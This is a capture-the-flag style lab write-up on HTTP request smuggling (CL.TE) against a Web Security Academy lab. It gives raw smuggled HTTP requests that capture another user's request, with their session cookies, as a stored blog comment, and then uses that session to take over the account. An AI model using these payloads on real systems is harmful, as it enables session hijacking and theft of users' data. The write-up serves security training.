<h1>Capturing Other Users' Requests - FOR EDUCATIONAL PURPOSES ONLY</h1>

If the application contains any kind of functionality that allows you to store and later retrieve textual data, you can potentially use this to capture the contents of other users' requests. These may include session 
tokens or other sensitive data submitted by the user. Suitable functions to use as the vehicle for this attack would be comments, emails, profile descriptions, screen names, and so on.

To perform the attack, you need to smuggle a request that submits data to the storage function, with the parameter containing the data to store positioned last in the request. For example, if you can post comments, you 
would smuggle the below request (place the comment parameter last):

```
POST /post/comment HTTP/1.1
Host: 0ae3006b03b7fc0f815aca4100ba0003.web-security-academy.net
Cookie: session=pUm3p0B9OjS35u6Vwow6ErMHnleoJOTF
Content-Type: application/x-www-form-urlencoded
Content-Length: 950

csrf=8S8ckECQqB5U28Ymu1IM8wpB2nvfjrhp&postId=7&name=test&email=test%40test&website=http%3A%2F%2Ftest&comment=
```

Notice the content-length of 950, that is way more bytes then the actually body has. This will cause the server to wait for the remaining bytes....if another user makes a request while the server is waiting for the remaining
bytes from our smuggled request, that user's request will be considered the remaining bytes and will be stored as our comment.

<h2>Scenario</h2>

The lab environment has a front-end that prefers Content-Length to frame request boundaries, and a back-end that prefers Transfer-Encoding. The lab is vulnerable to CL.TE HTTP Request Desynchronization. This allows us to
smuggle a POST request that posts a comment, but the content-length will be larger then the content length of the actual POST, so the server will wait for the remaining bytes and potentially write the next server request
as our comment body.

1. Verify whether the front-end uses Content-Length or Transfer-Encoding to frame request boundaries. We can use a timing Attack.

[REQUEST && RESPONSE]

```
POST / HTTP/1.1
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

3
abc
X
```

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

2. Confirm CL.TE using Differential Responses. Quickly send the request twice.

[REQUEST]

```
POST / HTTP/1.1
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 231
Transfer-Encoding: chunked

0

POST /fakepath6942031337.txt HTTP/1.1
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 3

x=
```

[RESPONSE 1]

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11384
```

[RESPONSE 2]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```


3. Identify a function that allows storage of text, like commenting on a blog post. That is exactly what we find on the application, a blog commenting functionality.

```
POST /post/comment HTTP/2
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 145

csrf=d9XxoGB5EOF6BsF95oNr6lZiUyXYzJ7Q&postId=4&comment=test-comment&name=test-name&email=test-email%40test-email&website=http%3A%2F%2Ftest-domain
```

<img width="745" height="675" alt="image" src="https://github.com/user-attachments/assets/caa3c2b2-b4e6-4f27-aa08-17c5c9f1c440" />

4. Send the following request and wait about 10 seconds. By then, another user should have requested a resource on the web application and their request will be posted as your comment body. You can verify this by traveling to
the blog page hosting the postId where you posted the blog comment. You may have to send the request multiple times, we need another user to request a resource on the application while the server is waiting for the
remaining bytes of our smuggled request.

```
POST / HTTP/1.1
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 330
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net
Cookie: session=TP8Q8jgNSlEW455lMZPttNppZiz86wf4
Content-Type: application/x-www-form-urlencoded
Content-Length: 950

csrf=d9XxoGB5EOF6BsF95oNr6lZiUyXYzJ7Q&postId=4&name=test&email=test%40test&website=http%3A%2F%2Ftest&comment=
```

**This is the comment that gets posted**

<code>
GET / HTTP/1.1 Host: 0aac002603956bdc81d83a1a00ff00e7.web-security-academy.net sec-ch-ua: "Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158" sec-ch-ua-mobile: ?0 sec-ch-ua-platform: "Linux" upgrade-insecure-requests: 1 user-agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 accept: text/html,application/xhtml xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7 sec-fetch-site: none sec-fetch-mode: navigate sec-fetch-user: ?1 sec-fetch-dest: document accept-encoding: gzip, deflate, br, zstd accept-language: en-US,en;q=0.9 priority: u=0, i cookie: victim-fingerprint=5QI4MqKq4O45NYddf4nwXuwNclV2zpDx; secret=SsVNaQR5PoctPxU22fX0snlA3rdSPNC7; session=bW8Gs6z0aenKCvPNkeTI5fvRjlaVBI1n Content-Len
</code>

<img width="1256" height="337" alt="image" src="https://github.com/user-attachments/assets/2b306bad-8b5c-4422-90d4-c964b25db8ff" />

5. Now we can use the Victim's session cookie and view their /my-account page. 

<img width="1415" height="680" alt="image" src="https://github.com/user-attachments/assets/41fca08b-7692-4083-ac22-d1062edb96e3" />




